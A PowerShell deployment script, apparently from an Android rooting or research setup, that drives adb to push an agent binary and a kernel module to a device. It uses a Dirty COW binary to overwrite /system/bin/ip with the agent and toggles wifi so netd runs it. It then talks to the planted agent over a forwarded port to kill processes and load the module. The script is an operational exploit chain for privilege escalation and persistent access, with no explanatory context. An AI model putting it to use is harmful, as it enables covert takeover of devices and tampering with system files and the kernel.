# deploy_kmod.ps1 <variant>  : install the netkmod agent via Dirty COW, trigger netd, load voldswitch.ko
param([string]$V = 'v0', [string]$Script = '')
[Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false)
$adb = '<PLATFORM_TOOLS>\adb.exe'
$tmp = '<WORKDIR>\adblog'
$env:TEMP = $tmp; $env:TMP = $tmp
$env:PYTHONIOENCODING = 'utf-8'
$py = 'python'
$elev = '<WORKDIR>\elev'
$ko = "$elev\kmod\out\voldswitch.$V.ko"
if (-not (Test-Path $ko)) { "missing $ko"; exit 1 }

"== 0. state"
& $adb devices
$oldpid = (& $adb shell "getprop sys.nr.agent").Trim()
"old agent: $oldpid"

"== 1. push"
& $adb push "$elev\dirtycow\out\netkmod" /data/local/tmp/netkmod | Out-Null
& $adb push $ko /data/local/tmp/vs.ko | Out-Null
& $adb shell "chmod 755 /data/local/tmp/netkmod; ls -l /data/local/tmp/netkmod /data/local/tmp/vs.ko"

"== 2. stop old agent"
if ($oldpid -match 'pid=(\d+)') {
  & $adb forward tcp:23948 tcp:23948 | Out-Null
  & $py "$elev\dirtycow\nrshell.py" 127.0.0.1 "kill $($Matches[1]); sleep 1; echo killed"
  Start-Sleep -Seconds 2
}
& $adb forward --remove tcp:23948 2>$null

"== 3. dirtycow /system/bin/ip <- netkmod"
& $adb shell "/data/local/tmp/dirtycow /system/bin/ip 1 /data/local/tmp/netkmod 40" 2>&1 | Select-Object -Last 4

"== 4. trigger netd (wifi toggle)"
& $adb shell "svc wifi disable; sleep 4; svc wifi enable; sleep 8; getprop sys.nr.agent"
Start-Sleep -Seconds 6
$newpid = (& $adb shell "getprop sys.nr.agent").Trim()
"agent now: $newpid"
if ($newpid -eq $oldpid) { "!! agent not restarted - netd did not exec ip"; }

"== 5. load module"
& $adb forward tcp:23948 tcp:23948 | Out-Null
if ($Script) { & $py "$elev\dirtycow\nrload.py" $ko $Script }
else { & $py "$elev\dirtycow\nrload.py" $ko }
